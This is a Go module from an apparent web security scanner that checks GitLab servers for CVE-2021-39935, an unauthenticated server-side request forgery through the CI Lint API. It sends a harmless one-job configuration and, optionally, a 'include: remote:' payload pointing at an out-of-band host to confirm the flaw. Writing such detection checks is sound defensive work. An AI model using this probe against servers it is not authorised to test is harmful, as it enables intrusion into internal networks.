package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GitLabCILint{}) }

const ruleGitLabCILint = "app.gitlab.cve-2021-39935"

// GitLabCILint checks GitLab for CVE-2021-39935 (10.5 up to 14.3.6, 14.4.4,
// 14.5.2): the CI Lint API, /api/v4/ci/lint, answers anyone, and a
// configuration's include: remote: makes GitLab fetch the URL it names,
// so anyone has the server request what it can reach. Exploited in the
// wild.
//
// On GitLab (its sign-in page), it posts the API a one-job configuration
// without credentials: linted (status valid) where fixed releases ask for
// a login is the finding (firm). With --oob, it lints a configuration
// that includes a remote file on the out-of-band host: the lookup makes
// it certain. GitLab refuses private addresses for the fetch by default,
// but looks the name up first.
type GitLabCILint struct{}

func (GitLabCILint) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.gitlab-ci-lint",
		Name: "GitLab CI Lint API without credentials (CVE-2021-39935)",
		Description: "On GitLab, posts the CI Lint API a configuration without credentials, and with --oob one including a file " +
			"from the out-of-band host: linted, or the host looked up, means anyone has GitLab request URLs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "gitlab", "ssrf"},
		Rules:         []string{ruleGitLabCILint},
	}
}

func (GitLabCILint) Run(ctx context.Context, env *engine.Env) error {
	signIn, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/users/sign_in"}).String())
	if err != nil || signIn.Response.StatusCode != http.StatusOK || !strings.Contains(string(signIn.Body), "GitLab") {
		return nil
	}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/api/v4/ci/lint"}).String()
	lint := func(content string) *httpx.Exchange {
		b, _ := json.Marshal(map[string]string{"content": content})
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(b))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/json")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	const job = "yawast:\n  script: echo yawast\n"
	ex := lint(job)
	if ex == nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(`"status":"valid"`)) {
		return nil
	}
	loc := finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "content", ParameterIn: "body"}
	sent := &inject.OOBProbe{}
	var payload string
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		return finding.Finding{RuleID: ruleGitLabCILint, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"shown": "the CI Lint API, without credentials, " +
				"fetched (or looked up) the remote include's host: anyone has GitLab request the URLs it can reach"})}, true
	})
	if ok {
		payload = "include:\n  remote: http://" + host + "/yawast.yml\n" + job
		if r := lint(payload); r != nil {
			sent.Sent(r)
		}
	}
	ev := ex.Evidence()
	ev.Payload = job
	ev.Highlight = `"status":"valid"`
	ev.Data = map[string]string{"shown": "the CI Lint API linted a configuration without credentials (fixed releases ask for a " +
		"login): its include: remote: fetches the URLs it names; --oob confirms it"}
	env.Emit(finding.Finding{RuleID: ruleGitLabCILint, Confidence: finding.ConfidenceFirm, Location: loc, Evidence: ev})
	return nil
}
